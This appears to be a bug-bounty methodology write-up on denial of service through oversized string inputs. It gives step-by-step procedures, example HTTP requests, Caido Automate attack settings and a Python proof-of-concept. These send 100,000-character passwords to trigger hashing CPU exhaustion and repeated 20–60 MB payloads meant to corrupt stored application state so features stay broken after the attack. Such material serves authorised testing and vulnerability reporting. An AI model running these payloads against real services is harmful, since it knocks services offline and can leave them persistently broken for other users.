# Long String Input Resource Exhaustion (DoS)

## Overview

Oversized string inputs to web application endpoints cause server-side resource exhaustion through two mechanisms: (1) CPU exhaustion in fields triggering expensive hashing operations, (2) application state corruption when large inputs overflow internal data structures or storage layers with no length validation. Both root from missing server-side input length validation; triggerable via single or small number of requests.

Severity: P3 Medium (server resource exhaustion / state corruption via oversized input).

---

## Indicators of Vulnerability

- POST parameters accepting free-form text with no observed server-side length cap
- Authentication fields (password, username, email) triggering hashing or regex validation
- Profile or form fields storing data directly to database without sanitisation
- Endpoints returning significantly delayed responses when input size increases
- 500 Internal Server Error responses after submitting large payloads
- Application state remaining broken or degraded after attack completes

---

## Variant 1: CPU Exhaustion via Oversized Hashing Input

### Exploitation Methodology

When server-side hashing function (bcrypt, PBKDF2, Argon2) receives long input (100,000+ chars), CPU time scales disproportionately. Memory pressure from buffering compounds effect. Single request to login/registration endpoint ties up worker thread for seconds; repeated requests saturate server.

**Target fields (rough impact order):**

1. **Password** — directly invokes hash on full input
2. **Username** — may trigger lookup hashing or indexed storage
3. **First/Last Name** — stored and potentially indexed
4. **Email Address** — long-string validation regex can trigger ReDoS
5. **Address fields** — database write operations
6. **Text areas / comment sections** — large payload storage and retrieval
7. **Search fields** — expensive full-text queries

**Procedure:**

1. Intercept registration, login, or profile update request in Caido.
2. Replace target field value with 100,000-character string.
3. Send modified request and observe: response time (5+ second delay indicates CPU bottleneck), HTTP status (500 = server failed), consistency.
4. Measure baseline response time on same endpoint with normal input, compare.

**Confirming exploitability:**

- Delta > 5s between normal and oversized input → server is CPU-bound
- Consistent `500` errors → server crashing under load
- Service degradation visible to other users during repeated requests → confirmed DoS

### Example Requests and Responses

**Normal registration request (baseline):**
```http
POST /api/v1/register HTTP/1.1
Host: target.example.com
Content-Type: application/x-www-form-urlencoded

username=testuser&password=NormalPassword123&email=test%40example.com
```

**DoS request with oversized password:**
```http
POST /api/v1/register HTTP/1.1
Host: target.example.com
Content-Type: application/x-www-form-urlencoded

username=testuser&password=AAAAAAAAAA[...×100000...]&email=test%40example.com
```

**Expected vulnerable response (arrives after significant delay):**
```http
HTTP/1.1 500 Internal Server Error
Content-Type: application/json

{"error": "Internal server error"}
```

---

## Variant 2: Application State Corruption via Oversized Parameter

### Exploitation Methodology

Some endpoints accept free-form parameters (notes, descriptions, metadata) persisted without length validation. Sending 20–60 MB payloads doesn't slow single request — it corrupts server-side state structures (database rows, in-memory objects, cached aggregates) so subsequent legitimate requests continue to fail even after attack stops.

**Procedure using Caido Automate:**

1. Identify POST endpoint storing free-form field (notes, comments, description).
2. Submit normal request, intercept in Caido.
3. Send to **Caido Automate**.
4. Highlight target parameter value as payload position (e.g., `notes_for_customer`).
5. Set attack type to **Battering Ram**.
6. Disable **"Make unmodified base request"**.
7. In **Payloads** tab, paste single large string (20–60 MB):
   ```
   AAAAAAAAAA[...repeated to 20–60 MB...]
   ```
8. Set request count to ~10.
9. Start attack. Monitor **Status** column — `500` responses indicate server failing.
10. After all requests complete, attempt affected feature with normal request — confirm endpoint remains broken.

### Example Requests and Responses

**Normal form submission:**
```http
POST /api/v1/appointments/create HTTP/1.1
Host: target.example.com
Content-Type: application/x-www-form-urlencoded
Cookie: session=<valid_session_token>

notes_for_customer=Please+bring+your+ID&appointment_date=2026-04-01
```

**Caido Automate DoS attack request:**
```http
POST /api/v1/appointments/create HTTP/1.1
Host: target.example.com
Content-Type: application/x-www-form-urlencoded
Cookie: session=<valid_session_token>

notes_for_customer=§PAYLOAD§&appointment_date=2026-04-01
```

**Automate payload configuration:**
```
Attack type:  Battering Ram
Payload type: Simple list
Payload:      AAAAAAAAAA[...×20,000,000 to 60,000,000 chars...]
Request count: 10
"Make unmodified base request": OFF
```

**Response during attack:**
```http
HTTP/1.1 500 Internal Server Error
{"error": "Internal server error"}
```

**Response after attack (state corruption confirmed):**
```http
HTTP/1.1 500 Internal Server Error
{"error": "Internal server error"}
```

---

## Validation and Impact Demonstration

### CONFIRM

1. Send normal request, record response time and status code.
2. Send single request with oversized payload (100,000 chars for hashing targets; 1–5 MB for storage targets).
3. If response delayed 5+ seconds or returns `500`, endpoint likely vulnerable.
4. Confirm across 2–3 repeated requests.

### EXPLOIT

1. Use Caido Automate (Battering Ram) to send 5–10 oversized requests.
2. Monitor status codes — consistent `500` confirms server unable to handle input.
3. For state-corruption: after attack, send normal request and confirm feature remains broken.
4. For CPU-exhaustion: monitor server response times from second session during attack.

### POC

```bash
# Variant 1 — CPU exhaustion (single request)
python3 -c "
import requests
payload = 'A' * 100000
r = requests.post(
    'https://target.example.com/api/v1/register',
    data={'username': 'testuser', 'password': payload, 'email': 'test@example.com'},
    timeout=60
)
print(r.status_code, r.elapsed.total_seconds())
"
```

---

## Key Takeaways

- Root cause: missing length validation — server accepts arbitrarily large inputs without guard.
- CPU exhaustion targets fields triggering expensive operations (hashing, regex, full-text indexing); single request causes measurable delay.
- State corruption targets stored fields; oversized values corrupt DB rows or in-memory structures → persistent failures outlasting attack.
- Caido Automate (Battering Ram) is standard tool: set target field as payload position, paste single large payload, send 5–10 requests.
- Severity typically P3 Medium; escalate to P2 High if: no auth required to reach endpoint, endpoint is critical (login/checkout), state corruption is permanent affecting multiple users.
